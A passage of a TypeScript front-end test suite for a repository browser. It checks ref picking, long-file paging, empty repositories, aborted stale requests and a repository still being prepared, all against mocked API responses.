  it("never prints the word undefined for a field the server left out", async () => {
    await open("/repositories/payments", {
      [`GET ${base}`]: { status: 200, body: { ...repository(), default_branch: undefined } },
    });
    await screen.findByRole("list", { name: "Files" });
    expect(document.body.textContent).not.toContain("undefined");
  });
});

describe("a long file", () => {
  it("of six hundred thousand lines draws only the page its address points into", async () => {
    await open("/repositories/payments?file=nl#L600001", {
      [`GET ${base}/blob?path=nl`]: { status: 200, body: blob("nl", { content: "\n".repeat(600001), size: 600001 }) },
    });
    const code = await screen.findByLabelText("Contents of nl");
    expect(code.querySelectorAll("li")).toHaveLength(1);
    expect(within(code).getByText("Lines 600,001 to 600,001 of 600,001 are shown.")).toBeTruthy();
  });
});

describe("the ref picker and the place kept", () => {
  const branches = {
    [`GET ${base}/refs?kind=branch&limit=50`]: {
      status: 200,
      body: { items: [ref("main"), ref("feature/x")] },
    },
    [`GET ${base}/refs?kind=tag&limit=50`]: {
      status: 200,
      body: { items: [ref("v1.0", { kind: "tag", is_default: false })] },
    },
  } as const;

  it("closes when a ref is chosen, and on a click outside it, and not on a click inside it", async () => {
    await open("/repositories/payments", {
      ...branches,
      [`GET ${base}/tree?ref=feature%2Fx&last_commits=true`]: { status: 200, body: tree([entry("X.md", "file")]) },
    });
    const toggle = await screen.findByRole("button", { name: "Branch or tag: main" });
    fireEvent.click(toggle);
    const list = await screen.findByRole("list", { name: "Branches to open" });
    fireEvent.pointerDown(screen.getByRole("searchbox", { name: "Find a branch" }));
    expect(screen.queryByRole("list", { name: "Branches to open" })).toBeTruthy();
    fireEvent.pointerDown(document.body);
    expect(screen.queryByRole("list", { name: "Branches to open" })).toBeNull();
    fireEvent.click(toggle);
    fireEvent.click(
      within(await screen.findByRole("list", { name: "Branches to open" })).getByRole("link", { name: "feature/x" }),
    );
    expect(await screen.findByText("X.md")).toBeTruthy();
    expect(screen.queryByRole("list", { name: "Branches to open" })).toBeNull();
    expect(list.isConnected).toBe(false);
  });

  it("keeps the folder or the file in the link to another ref, and offers the top where it is not", async () => {
    await open("/repositories/payments?path=src", {
      ...branches,
      [`GET ${base}/tree?path=src&last_commits=true`]: { status: 200, body: tree([], "src") },
    });
    fireEvent.click(await screen.findByRole("button", { name: "Branch or tag: main" }));
    fireEvent.click(screen.getByRole("button", { name: "Tags" }));
    expect((await screen.findByRole("link", { name: "v1.0" })).getAttribute("href")).toBe(
      "/repositories/payments?ref=v1.0&path=src",
    );
    cleanup();
    await open("/repositories/payments?file=src%2Fa.go", {
      ...branches,
      [`GET ${base}/blob?path=src%2Fa.go`]: { status: 200, body: blob("src/a.go") },
    });
    fireEvent.click(await screen.findByRole("button", { name: "Branch or tag: main" }));
    expect((await screen.findByRole("link", { name: "feature/x" })).getAttribute("href")).toBe(
      "/repositories/payments?ref=feature%2Fx&file=src%2Fa.go",
    );
    cleanup();
    await open("/repositories/payments?ref=v1.0&path=src", {
      [`GET ${base}/tree?ref=v1.0&path=src&last_commits=true`]: problem(404, "not_found"),
    });
    expect(await screen.findByRole("heading", { name: "This folder was not found" })).toBeTruthy();
    expect(screen.getByRole("link", { name: "Open the top of the repository" }).getAttribute("href")).toBe(
      "/repositories/payments?ref=v1.0",
    );
  });

  it("keeps the ref in the parent links of a commit and in the way back", async () => {
    await open(`/repositories/payments?tab=commits&ref=dev&commit=${sha(5)}`, {
      [`GET ${base}/commits/${sha(5)}`]: {
        status: 200,
        body: {
          id: sha(5),
          subject: "S",
          message: "S",
          author: "Ann",
          authored_at: "2026-03-01T10:00:00Z",
          committed_at: "2026-03-01T10:00:00Z",
          committer: "Ann",
          parents: [sha(4)],
          signature: { present: false },
          additions: 0,
          deletions: 0,
          files_truncated: false,
          files: [],
        },
      },
    });
    const parent = await screen.findByRole("link", { name: sha(4).slice(0, 10) });
    expect(parent.getAttribute("href")).toBe(`/repositories/payments?tab=commits&ref=dev&commit=${sha(4)}`);
    expect(screen.getByRole("link", { name: "Back to the commits" }).getAttribute("href")).toBe(
      "/repositories/payments?tab=commits&ref=dev",
    );
  });
});

describe("a repository with no branch", () => {
  const none = {
    [`GET ${base}/refs?kind=branch&limit=100`]: { status: 200, body: { items: [] } },
  } as const;

  it("with tags is not empty: it says there are no branches", async () => {
    await open("/repositories/payments", {
      ...none,
      [`GET ${base}/refs?kind=tag&limit=1`]: { status: 200, body: { items: [ref("v1", { kind: "tag" })] } },
    });
    expect(await screen.findByRole("heading", { name: "This repository has no branches" })).toBeTruthy();
    expect(screen.queryByRole("heading", { name: "This repository is empty" })).toBeNull();
  });

  it("with tags shows the files at a tag that is asked for", async () => {
    await open("/repositories/payments?ref=v1", {
      ...none,
      [`GET ${base}/refs?kind=tag&limit=1`]: { status: 200, body: { items: [ref("v1", { kind: "tag" })] } },
      [`GET ${base}/tree?ref=v1&last_commits=true`]: { status: 200, body: tree([entry("T.md", "file")]) },
    });
    expect(await screen.findByText("T.md")).toBeTruthy();
  });

  it("with nothing at all shows the push card even when a ref is asked for, and reads no files", async () => {
    const sent = await open("/repositories/payments?ref=gone", {
      ...none,
      [`GET ${base}/refs?kind=tag&limit=1`]: { status: 200, body: { items: [] } },
    });
    expect(await screen.findByRole("heading", { name: "This repository is empty" })).toBeTruthy();
    expect(sent.some((s) => s.route.includes("/tree"))).toBe(false);
  });

  it("says a list that is not there in a sentence", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/refs?kind=branch&limit=100`]: problem(404, "not_found"),
    });
    expect(
      await screen.findByRole("heading", { name: "The repository's list of branches was not found" }),
    ).toBeTruthy();
    cleanup();
    await open("/repositories/payments", { [`GET ${base}/tree?last_commits=true`]: problem(404, "not_found") });
    expect(await screen.findByRole("heading", { name: "The repository's file list was not found" })).toBeTruthy();
  });
});

describe("reads that are no longer wanted", () => {
  const slow = { release: (): void => undefined, signal: null as AbortSignal | null };
  const hold = () => {
    const inner = globalThis.fetch;
    vi.stubGlobal("fetch", (url: string, init: RequestInit) => {
      if (!url.includes("ref=slow")) {
        return inner(url, init);
      }
      slow.signal = init.signal ?? null;
      return new Promise<Response>((resolve) => {
        slow.release = () =>
          resolve(
            new Response(JSON.stringify(tree([entry("slow.md", "file")])), {
              status: 200,
              headers: { "Content-Type": "application/json", "X-Request-Id": "r" },
            }),
          );
      });
    });
  };

  it("ignores the answer of a ref that was left for another", async () => {
    await open("/repositories/payments", {
      [`GET ${base}/tree?ref=fast&last_commits=true`]: { status: 200, body: tree([entry("fast.md", "file")]) },
    });
    await screen.findByRole("list", { name: "Files" });
    hold();
    go("/repositories/payments?ref=slow");
    await waitFor(() => expect(slow.signal).not.toBeNull());
    go("/repositories/payments?ref=fast");
    expect(await screen.findByText("fast.md")).toBeTruthy();
    expect(slow.signal?.aborted).toBe(true);
    await act(async () => {
      slow.release();
      await Promise.resolve();
    });
    expect(screen.queryByText("slow.md")).toBeNull();
    expect(screen.getByText("fast.md")).toBeTruthy();
  });

  it("stops a read when the page goes away", async () => {
    await open("/repositories/payments", {});
    await screen.findByRole("list", { name: "Files" });
    hold();
    go("/repositories/payments?ref=slow");
    await waitFor(() => expect(slow.signal).not.toBeNull());
    expect(slow.signal?.aborted).toBe(false);
    cleanup();
    expect(slow.signal?.aborted).toBe(true);
  });
});

describe("a repository that is being made", () => {
  it("says so in place of its code, and moves on by itself when it is made", async () => {
    await open("/repositories/payments", {
      [`GET ${base}`]: [
        { status: 200, body: repository({ storage: "preparing", storage_detail: "The Git server is making it." }) },
        { status: 200, body: repository({ storage: "ready" }) },
      ],
    });
    expect(await screen.findByText("Being made")).toBeTruthy();
    expect(screen.queryByRole("link", { name: "Branches" })).toBeNull();
    await waitFor(() => expect(screen.getByRole("link", { name: "Branches" })).toBeTruthy(), { timeout: 5000 });
  });

  it("offers to ask again for one that was not made", async () => {
    const sent = await open("/repositories/payments", {
      [`GET ${base}`]: {
        status: 200,
        body: repository({ storage: "failed", storage_detail: "The Git server's disk is full." }),
      },
      [`POST ${base}/prepare`]: {
        status: 200,
        body: repository({ storage: "preparing", storage_detail: "It is being made." }),
      },
    });
    fireEvent.click(await screen.findByRole("button", { name: "Try again" }));
    expect(await screen.findByText("Being made")).toBeTruthy();
    expect(sent.some((c) => c.route.endsWith("/prepare"))).toBe(true);
  });
});
